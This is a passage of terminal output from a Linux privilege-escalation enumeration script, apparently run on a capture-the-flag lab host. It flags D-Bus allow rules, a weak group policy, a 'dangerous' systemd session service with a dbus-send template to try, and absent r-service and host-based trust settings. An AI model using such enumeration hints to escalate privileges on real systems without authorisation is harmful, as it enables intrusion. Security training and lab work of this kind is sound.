            <allow send_destination="com.ubuntu.SoftwareProperties"
            <allow send_destination="com.ubuntu.DeviceDriver"
Analyzing /etc/dbus-1/system.d/org.freedesktop.Accounts.conf:
  └─(Allow rules in default context)
             └─     <allow send_destination="org.freedesktop.Accounts"/>
            <allow send_destination="org.freedesktop.Accounts"
            <allow send_destination="org.freedesktop.Accounts"
Analyzing /etc/dbus-1/system.d/org.freedesktop.ModemManager1.conf:
  └─(Allow rules in default context)
             └─     <!-- Methods listed here are explicitly allowed or PolicyKit protected.
Analyzing /etc/dbus-1/system.d/org.freedesktop.PackageKit.conf:
  └─(Allow rules in default context)
             └─     <allow send_destination="org.freedesktop.PackageKit"
            <allow send_destination="org.freedesktop.PackageKit"
            <allow send_destination="org.freedesktop.PackageKit"
Analyzing /etc/dbus-1/system.d/org.freedesktop.thermald.conf:
  └─(Weak group policy found)
     └─         <policy group="power">
  └─(Allow rules in default context)
             └─                 <allow receive_sender="org.freedesktop.thermald"/>

══╣ D-Bus Session Bus Analysis
(Access to session bus available)
           string "org.freedesktop.DBus"
           string "org.freedesktop.systemd1"
           string ":1.0"
           string ":1.2"
  └─(Known dangerous session service: org.freedesktop.systemd1)
     └─ Try: dbus-send --session --dest=org.freedesktop.systemd1 / [Interface] [Method] [Arguments]

╔══════════╣ Legacy r-commands (rsh/rlogin/rexec) and host-based trust

══╣ Listening r-services (TCP 512-514)

══╣ systemd units exposing r-services
rlogin|rsh|rexec units Not Found

══╣ inetd/xinetd configuration for r-services
/etc/inetd.conf Not Found
/etc/xinetd.d Not Found

══╣ Installed r-service server packages
  No related packages found via dpkg

══╣ /etc/hosts.equiv and /etc/shosts.equiv

══╣ Per-user .rhosts files
.rhosts Not Found

══╣ PAM rhosts authentication
/etc/pam.d/rlogin|rsh Not Found

══╣ SSH HostbasedAuthentication
  HostbasedAuthentication no or not set

══╣ Potential DNS control indicators (local)
  Not detected

╔══════════╣ Crontab UI (root) misconfiguration checks
╚ https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#scheduledcron-jobs
crontab-ui Not Found
marco@codeparttwo:~$